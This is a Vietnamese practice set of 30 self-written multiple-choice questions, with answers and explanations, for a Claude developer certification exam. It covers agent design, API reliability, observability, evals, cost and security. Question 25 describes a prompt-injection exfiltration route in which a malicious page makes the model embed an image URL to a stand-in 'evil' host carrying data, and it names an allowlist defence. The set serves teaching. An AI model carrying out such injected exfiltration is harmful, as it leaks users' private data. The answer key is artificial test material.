# Luyện tập CCDV-P: 30 câu có đáp án

Phân bổ gần theo tỉ trọng đề. Đây là câu **tự soạn**, không phải câu hỏi thi thật. Ba câu mẫu chính thức nằm ở mục 7 của [exam guide](https://cc.sj-cdn.net/instructor/6nizmqk8tpzpfjvt6qmmav7rh/public/1794947325/Claude_Certified_Developer-Professional_Exam_Guide.pdf), nên làm sau khi học xong.

**Nhịp độ:** đề thật có 70 câu trong 120 phút, khoảng 103 giây mỗi câu. Ba mươi câu này nên xong trong 50 phút. Ghi đáp án ra giấy rồi mới mở.

## Cách loại đáp án

| Đáp án sai thường có dạng | Vì sao sai |
|---|---|
| "Tăng retry", "tăng timeout" | Không phân loại lỗi |
| "Thêm chỉ dẫn mạnh hơn vào prompt" cho việc bắt buộc | Prompt không cưỡng chế được |
| "Ghi log đầy đủ" để ngăn chặn | Log là phát hiện |
| "Đổi sang model lớn hơn" khi chưa tìm lớp lỗi | Chữa triệu chứng |
| "Tìm nguyên nhân gốc trước" khi đang có sự cố | Mitigate trước |
| "Trung bình đã tăng" | Che slice bị tụt |
| "Thêm agent" | Thêm điểm bàn giao |

---


## Domain 1: Kiến trúc agent (5 câu)


### 1
Một agent điều tra sự cố đọc log của 12 dịch vụ rồi viết kết luận. Context đầy trước khi đọc xong. Các dịch vụ độc lập với nhau. Thay đổi nào phù hợp nhất?

- **A.** Chuyển sang model có cửa sổ context lớn hơn và giữ nguyên một agent.
- **B.** Giao mỗi dịch vụ cho một worker, worker trả về phát hiện có cấu trúc kèm id log.
- **C.** Giao mỗi dịch vụ cho một worker, worker trả toàn bộ transcript để supervisor không mất chi tiết.
- **D.** Thêm chỉ dẫn yêu cầu agent đọc log ngắn gọn hơn.

<details><summary>Đáp án</summary>

**B.** Subtask độc lập, đọc nhiều trả ít: đúng ca để fan-out. C làm supervisor đầy context y như cũ. A chỉ dời giới hạn. D là đề nghị, không đổi lượng log.
</details>

### 2
Agent đặt vé lưu checkpoint sau mỗi bước. Sau khi node bị thu hồi, một số khách bị đặt hai vé. Sửa gốc là gì?

- **A.** Lưu checkpoint trước và sau mỗi bước.
- **B.** Khi resume thì chạy lại từ đầu để trạng thái nhất quán.
- **C.** Yêu cầu model kiểm tra vé đã tồn tại trước khi đặt.
- **D.** Gửi khoá idempotency suy ra từ mã lần chạy và tên bước khi gọi tool đặt vé.

<details><summary>Đáp án</summary>

**D.** Crash rơi vào khe giữa side effect và checkpoint. A vẫn không biết lệnh gọi đã thành công hay chưa. B đặt lại mọi thứ. C là xác suất và có race.
</details>

### 3
Trace 30 ngày: 96% lần chạy của agent phân loại hoá đơn gọi đúng 3 tool theo cùng thứ tự. 4% còn lại là hoá đơn viết tay. Bước tiếp theo hợp lý nhất?

- **A.** Giữ agent vì nó đang chạy tốt và linh hoạt.
- **B.** Chuyển toàn bộ sang workflow và từ chối hoá đơn viết tay.
- **C.** Chuyển đường chính thành workflow, định tuyến hoá đơn viết tay sang agent, so cost per success.
- **D.** Tách thành ba agent, mỗi agent phụ trách một tool.

<details><summary>Đáp án</summary>

**C.** Đường đi cố định thì đưa vào code; phần đuôi dài giữ tự chủ. D thêm điểm bàn giao mà không thêm lợi ích.
</details>

### 4
Agent chạy 60 lượt. Sau lượt 30 cần thêm luật 'từ giờ chỉ trả lời bằng tiếng Nhật'. Cách nào giữ được cache trên các model gần đây?

- **A.** Sửa system prompt ở đầu request.
- **B.** Nối thêm một message vai trò `system` vào cuối `messages`.
- **C.** Thêm một tool tên `japanese_mode` vào danh sách tool.
- **D.** Xoá 30 lượt đầu để prompt ngắn lại.

<details><summary>Đáp án</summary>

**B.** Cache khớp theo tiền tố. A mất cache từ system trở đi, C mất toàn bộ vì tool đứng đầu, D đổi tiền tố và mất thông tin.
</details>

### 5
Agent pháp lý chạy dài phải trích nguyên văn điều khoản ở bản kết luận. Context sắp đầy. Chọn HAI.

- **A.** Bật compaction và để bản tóm tắt giữ các điều khoản.
- **B.** Lưu nguyên văn điều khoản kèm mã nguồn ra kho ngoài và đọc lại khi viết kết luận.
- **C.** Dùng context editing để xoá các kết quả tool cũ có thể truy xuất lại.
- **D.** Tăng `max_tokens`.
- **E.** Giảm effort để model suy nghĩ ít hơn.

<details><summary>Đáp án</summary>

**B, C.** Tóm tắt làm mất câu chữ nên A sai cho phần phải trích dẫn. D là trần output, không phải cửa sổ context. E không giải quyết lịch sử dài.
</details>

## Domain 2: Tích hợp và độ tin cậy (6 câu)


### 6
Dịch vụ nhận 429 với `error_code` là `enforced_spend_limit_reached` và không có `retry-after`. Đường retry đang backoff mãi. Xử lý đúng?

- **A.** Tăng trần backoff lên 10 phút.
- **B.** Xem như 529 và chuyển sang model nhỏ hơn cùng tổ chức.
- **C.** Ngừng retry, bật chế độ suy giảm và báo người phụ trách hạn mức chi tiêu.
- **D.** Chia request thành nhiều request nhỏ hơn.

<details><summary>Đáp án</summary>

**C.** Hết hạn mức chi tiêu không tự hồi trong vài phút. Cùng mã 429 nhưng khác bản chất, nên phải đọc chi tiết lỗi. B vẫn dính hạn mức của cả tổ chức.
</details>

### 7
Hệ thống chat nền tảng nhiều tenant dùng một hàng đợi. Một khách nạp 50.000 việc nền, các khách khác chờ hàng phút. Sửa gì?

- **A.** Hàng đợi và quota theo tenant, phục vụ xoay vòng, việc nền chuyển sang Batches API.
- **B.** Tăng số worker đọc hàng đợi chung.
- **C.** Tăng số lần retry cho các khách bị chậm.
- **D.** Ưu tiên request ngắn trước.

<details><summary>Đáp án</summary>

**A.** Vấn đề là cách ly. B tới giới hạn API thì vẫn nghẽn. C thêm tải. D không ngăn tenant lớn gửi 50.000 request ngắn.
</details>

### 8
MCP server nội bộ nhận access token của người dùng và cần gọi API nhân sự phía sau. Thiết kế đúng?

- **A.** Chuyển tiếp token của người dùng tới API nhân sự để giữ danh tính.
- **B.** Kiểm tra token được cấp cho chính MCP server, rồi lấy token riêng cho API nhân sự với scope tối thiểu.
- **C.** Dùng một API key quản trị chung cho API nhân sự.
- **D.** Cho phép client gửi token qua query string để dễ debug.

<details><summary>Đáp án</summary>

**B.** Token passthrough bị cấm trong đặc tả MCP. C biến server thành confused deputy. D làm token lọt vào log.
</details>

### 9
Đội muốn nâng model và viết lại prompt trong cùng một release vì 'đằng nào cũng phải eval'. Rủi ro chính?

- **A.** Chi phí eval tăng gấp đôi.
- **B.** Cache bị mất trong ngày đầu.
- **C.** Người dùng khó chịu vì văn phong đổi.
- **D.** Có regression thì không biết do thay đổi nào, và khó rollback đúng phần.

<details><summary>Đáp án</summary>

**D.** Một biến mỗi lần. Các rủi ro khác có thật nhưng nhỏ và tạm thời.
</details>

### 10
RAG trả lời sai câu hỏi về mã linh kiện `XZ-4410B`. Chunk đúng có trong index nhưng không có trong 50 ứng viên đầu. Sửa ở đâu?

- **A.** Viết lại prompt yêu cầu trả lời chính xác hơn.
- **B.** Thêm reranker cho 50 ứng viên.
- **C.** Thêm tìm kiếm lexical và gộp với vector (hybrid).
- **D.** Tăng effort.

<details><summary>Đáp án</summary>

**C.** Hỏng ở search: embedding yếu với định danh chính xác. Reranker chỉ xếp lại thứ đã có trong 50. A và D tác động ở generation.
</details>

### 11
Chuẩn bị fallback từ Claude API sang Amazon Bedrock. Request chính dùng tool use, prompt caching, và code execution phía máy chủ. Chọn HAI việc cần làm trước khi tin vào fallback.

- **A.** Thiết kế bản request rút gọn không cần code execution cho đường fallback.
- **B.** Tăng timeout lên 10 phút cho đường fallback.
- **C.** Diễn tập chuyển đổi định kỳ và chạy regression suite trên đường fallback.
- **D.** Sao chép cache sang nền tảng mới.
- **E.** Bỏ prompt caching ở đường chính để hai bên giống nhau.

<details><summary>Đáp án</summary>

**A, C.** Code execution không có trên Bedrock (12/2026). Cache không sao chép được giữa nền tảng. E hy sinh đường chính vô ích.
</details>

## Domain 3: Observability (4 câu)


### 12
Ứng dụng y tế chạy với ZDR. Kỹ sư ghi toàn bộ prompt vào hệ thống log công ty để debug. Nhận xét đúng?

- **A.** Ổn, vì ZDR bảo vệ dữ liệu ở mọi nơi.
- **B.** Ổn nếu log chỉ giữ 30 ngày.
- **C.** Không được dùng trace cùng với ZDR.
- **D.** ZDR chỉ áp dụng phía nhà cung cấp; nên ghi metadata, id nguồn và hash, tắt nội dung ở production.

<details><summary>Đáp án</summary>

**D.** Dữ liệu do bạn tự ghi vẫn nằm trong hệ thống của bạn. Trace vẫn dùng được, chỉ cần không chứa nội dung.
</details>

### 13
SLO 99,9%. Đội bị đánh thức nhiều lần bởi các đỉnh lỗi 3 phút tự hết, nhưng lại bỏ lỡ một đợt lỗi 1% kéo dài 20 giờ. Sửa?

- **A.** Nâng ngưỡng cảnh báo tức thời.
- **B.** Cảnh báo theo burn rate với cặp cửa sổ dài và ngắn.
- **C.** Hạ ngưỡng cảnh báo tức thời.
- **D.** Chuyển mọi cảnh báo thành email.

<details><summary>Đáp án</summary>

**B.** Nâng ngưỡng bỏ lỡ thêm chỗ rò, hạ ngưỡng thêm báo động giả. Burn rate đo đúng thứ quan trọng: tốc độ mất ngân sách.
</details>

### 14
Trace đầy đủ quá tốn chỗ, chỉ giữ được 2%. Lỗi chiếm 0,5% lưu lượng. Chính sách lấy mẫu?

- **A.** Quyết định sau khi trace kết thúc: giữ mọi trace lỗi, từ chối, chậm, đắt, cộng một nền ngẫu nhiên.
- **B.** Lấy ngẫu nhiên đều 2% ngay khi request bắt đầu.
- **C.** Chỉ giữ trace lỗi.
- **D.** Giữ 2% đầu tiên mỗi ngày.

<details><summary>Đáp án</summary>

**A.** B vứt 98% số lỗi. C không còn nhóm khoẻ mạnh để so sánh cohort. D lệch theo giờ.
</details>

### 15
Sau khi nâng model, HTTP 200 và độ trễ không đổi, khiếu nại tăng dần trong hai tuần. Tín hiệu nào phát hiện sớm nhất?

- **A.** Tỷ lệ lỗi 5xx theo giờ.
- **B.** Số request mỗi phút.
- **C.** Phân bố `stop_reason` và điểm chất lượng lấy mẫu so với baseline trước khi nâng.
- **D.** Mức dùng CPU của gateway.

<details><summary>Đáp án</summary>

**C.** Đây là drift chất lượng, mọi chỉ số hạ tầng đều mù với nó.
</details>

## Domain 4: Debug và sự cố (3 câu)


### 16
Hệ thống ba agent cho kết luận sai ở agent cuối. Input của agent cuối đã chứa một con số sai. Điều tra tiếp thế nào?

- **A.** Sửa prompt của agent cuối để nó nghi ngờ input.
- **B.** Lần ngược tới lần bàn giao đầu tiên có con số sai và kiểm tra request, output tool ở đó.
- **C.** Đổi agent cuối sang model lớn hơn.
- **D.** Chạy lại toàn hệ thống tới khi đúng.

<details><summary>Đáp án</summary>

**B.** Nơi lộ lỗi không phải nơi sinh lỗi.
</details>

### 17
10:00 đổi mô tả một tool. 10:15 số lần gọi tool sai tăng gấp 6. Hành động đầu tiên?

- **A.** Mở postmortem.
- **B.** Viết thêm ví dụ vào system prompt và deploy ngay.
- **C.** Đọc 200 trace để chắc chắn về nguyên nhân.
- **D.** Khôi phục mô tả tool cũ rồi xác nhận chỉ số hồi phục.

<details><summary>Đáp án</summary>

**D.** Mitigate trước. Mô tả tool cũng là một thay đổi có thể rollback. B là thay đổi thứ hai chưa eval giữa sự cố.
</details>

### 18
Lỗi xảy ra khoảng 1 trong 10 lần với cùng input. Kỹ sư sửa prompt, chạy lại 5 lần đều đúng và muốn đóng ticket. Phản hồi đúng nhất?

- **A.** Chưa đủ: chưa sửa gì thì 5 lần đúng liên tiếp vẫn xảy ra khoảng 59%. Chạy nhiều lần hơn và so tỷ lệ trước, sau.
- **B.** Đủ, vì 5 lần đúng liên tiếp cho thấy xu hướng.
- **C.** Đặt temperature bằng 0 rồi chạy lại một lần.
- **D.** Đóng ticket nhưng thêm retry để phòng.

<details><summary>Đáp án</summary>

**A.** 0,9⁵ ≈ 0,59. C không đảm bảo tất định, và nhiều model mới không còn nhận tham số này.
</details>

## Domain 5: Evaluation (4 câu)


### 19
Bản prompt mới nâng điểm trung bình từ 88% lên 91%, nhưng slice 'huỷ hợp đồng' (4% số ca) giảm từ 93% xuống 71%. Cổng release nên?

- **A.** Cho qua, vì trung bình tăng và slice nhỏ.
- **B.** Cho qua, theo dõi slice đó trên production.
- **C.** Chặn, vì vi phạm ngưỡng theo slice đã chốt trước.
- **D.** Bỏ slice đó khỏi suite vì quá ít ca.

<details><summary>Đáp án</summary>

**C.** Slice hiếm thường là slice đắt. Số trung bình che regression. Nếu slice ít ca, thêm ca chứ đừng bỏ.
</details>

### 20
Judge chấm từng bản tóm tắt. Phân tích cho thấy điểm tăng đều theo độ dài, trong khi người chấm không có xu hướng đó. Làm gì trước?

- **A.** Sửa rubric với ví dụ neo nêu rõ độ dài không cộng điểm, rồi đo lại đồng ý trên held-out.
- **B.** Đảo thứ tự các bản tóm tắt.
- **C.** Cắt mọi bản tóm tắt về cùng độ dài trước khi release.
- **D.** Nâng ngưỡng đạt.

<details><summary>Đáp án</summary>

**A.** Verbosity bias. Đảo thứ tự chữa position bias và chỉ có nghĩa khi so cặp.
</details>

### 21
Eval offline ổn định ở 99% suốt ba tháng, qua nhiều bản prompt rất khác nhau. Điều này gợi ý gì?

- **A.** Sản phẩm đã hoàn thiện, có thể giảm eval.
- **B.** Judge bị position bias.
- **C.** Cần hạ ngưỡng để release nhanh hơn.
- **D.** Suite đã bão hoà: thêm ca khó và ca lấy từ lỗi production.

<details><summary>Đáp án</summary>

**D.** Thước đo không phân biệt được các bản khác nhau thì không còn thông tin.
</details>

### 22
Chọn HAI thực hành đúng cho A/B test một prompt mới trên traffic thật.

- **A.** Dừng ngay khi bản mới dẫn trước.
- **B.** Khai báo metric chính và cỡ mẫu trước khi chạy.
- **C.** Chọn metric đẹp nhất sau khi có kết quả.
- **D.** Theo dõi guardrail metric như chi phí, độ trễ, tỷ lệ từ chối.
- **E.** Chia theo từng request để cân mẫu nhanh.

<details><summary>Đáp án</summary>

**B, D.** A và C tạo kết quả dương tính giả. E khiến một người dùng gặp cả hai bản trong một phiên.
</details>

## Domain 6: Chi phí và độ trễ (2 câu)


### 23
Hoá đơn tăng 40% dù số tác vụ không đổi. `cache_read_input_tokens` rơi về 0 từ hôm đội 'làm sạch' code dựng danh sách tool từ một set. Nguyên nhân khả dĩ nhất?

- **A.** Giá model tăng.
- **B.** Thứ tự tool đổi giữa các request nên tiền tố cache không khớp.
- **C.** TTL cache quá dài.
- **D.** Tool trả về kết quả lớn hơn.

<details><summary>Đáp án</summary>

**B.** Tool đứng đầu prompt. Set không có thứ tự ổn định giữa các process, nên mỗi lần dựng ra một tiền tố khác. Sửa bằng cách sắp xếp theo tên.
</details>

### 24
Dịch vụ nền nhận JSON hoàn chỉnh rồi ghi database, tổng thời gian 9 giây, trong đó 7 giây là sinh output dài nhiều trường không ai dùng. Cách hiệu quả nhất?

- **A.** Bật streaming.
- **B.** Cache system prompt.
- **C.** Bỏ các trường thừa khỏi schema output.
- **D.** Chuyển sang Batches API.

<details><summary>Đáp án</summary>

**C.** Đo rồi cắt phần lớn nhất. Streaming không giảm tổng thời gian và không ai đang nhìn. Cache chỉ rút phần xử lý input. Batch làm chậm hơn.
</details>

## Domain 7: Guardrail và bảo mật (3 câu)


### 25
Agent nghiên cứu đọc web tuỳ ý và đọc được wiki nội bộ. Nó hiển thị câu trả lời dạng Markdown, ảnh tự tải. Đường rò rỉ nào hay bị bỏ sót nhất, và chặn thế nào?

- **A.** Model nhớ dữ liệu; chặn bằng cách xoá hội thoại.
- **B.** Người dùng chụp màn hình; chặn bằng watermark.
- **C.** Wiki bị sửa; chặn bằng sao lưu.
- **D.** URL ảnh mang dữ liệu trong query string; chặn bằng allowlist host được tải ảnh.

<details><summary>Đáp án</summary>

**D.** Trang độc bảo model chèn ảnh `https://evil/?d=<dữ liệu>`, trình duyệt tự gửi. Đủ bộ ba dù agent không có tool gửi nào.
</details>

### 26
Pipeline đã chuyển sang workload identity federation, nhưng khi xoay key cũ thì pipeline ngừng chạy. Giải thích hợp lý nhất?

- **A.** Biến `ANTHROPIC_API_KEY` còn trong môi trường và được ưu tiên, nên federation chưa từng được dùng.
- **B.** Federation cần API key để đổi token.
- **C.** JWT của nền tảng đã hết hạn cùng lúc.
- **D.** Service account cần xoay cùng key.

<details><summary>Đáp án</summary>

**A.** Credential tĩnh được xét trước federation. Gỡ biến ở mọi nơi rồi xác nhận danh tính đang dùng.
</details>

### 27
Chọn HAI kiểm soát mang tính NGĂN CHẶN cho agent có quyền chạy lệnh trên máy chủ.

- **A.** Ghi mọi lệnh vào SIEM.
- **B.** Chạy trong sandbox không có credential production và chỉ cho egress theo allowlist.
- **C.** Thêm 'không bao giờ chạy lệnh nguy hiểm' vào system prompt.
- **D.** Policy hook chặn lệnh ngoài allowlist trước khi thực thi.
- **E.** Gửi báo cáo hàng tuần cho đội bảo mật.

<details><summary>Đáp án</summary>

**B, D.** A và E là phát hiện. C là đề nghị cho model.
</details>

## Domain 8: Đội agent (3 câu)


### 28
Đội tăng từ 5 lên 20 agent song song. Số PR mở tăng 4 lần, số PR merge mỗi tuần không đổi, thời gian chờ review tăng 5 lần. Làm gì?

- **A.** Tăng lên 40 agent để bù.
- **B.** Cho agent tự merge khi test qua.
- **C.** Giảm mức song song về năng lực review và đầu tư kiểm chứng tự động để lọc trước cho người.
- **D.** Yêu cầu người review duyệt nhanh hơn.

<details><summary>Đáp án</summary>

**C.** Nút thắt là kiểm chứng. A làm hàng đợi dài hơn. B bỏ mất giám sát ở thay đổi rủi ro cao.
</details>

### 29
Agent phản ứng khi CI hỏng trên PR từ fork công khai. Thiết kế nào an toàn nhất?

- **A.** Chạy với quyền ghi vào `main` để sửa nhanh.
- **B.** Chạy trong sandbox không có secret production, quyền chỉ đọc repo, đề xuất sửa bằng PR hoặc nhận xét.
- **C.** Chạy với secret production nhưng log đầy đủ.
- **D.** Chỉ dặn agent bỏ qua chỉ dẫn trong log.

<details><summary>Đáp án</summary>

**B.** Log và code từ fork là input không tin cậy. Gỡ dữ liệu nhạy cảm và quyền ghi là cắt bộ ba.
</details>

### 30
Tổ chức đặt `allowedMcpServers` trong managed settings, nhưng nhân viên vẫn thêm được server khác qua settings cá nhân. Thiếu gì?

- **A.** `allowManagedMcpServersOnly: true` trong managed settings.
- **B.** Một dòng cấm trong CLAUDE.md.
- **C.** Đặt cùng danh sách trong project settings.
- **D.** `allowManagedHooksOnly: true`.

<details><summary>Đáp án</summary>

**A.** Mặc định allowlist từ các tầng được gộp lại. CLAUDE.md là hướng dẫn, không phải cưỡng chế. D chỉ quản lý hook.
</details>

---

## Chấm điểm

Tính theo từng domain, không chỉ tổng. Với mỗi câu sai, ghi lại **bạn đã nhầm loại nào** trong bảng "Cách loại đáp án". Domain nào sai từ hai câu trở lên thì đọc lại bài và chạy lab tương ứng.

Quay lại [README](../README.md)
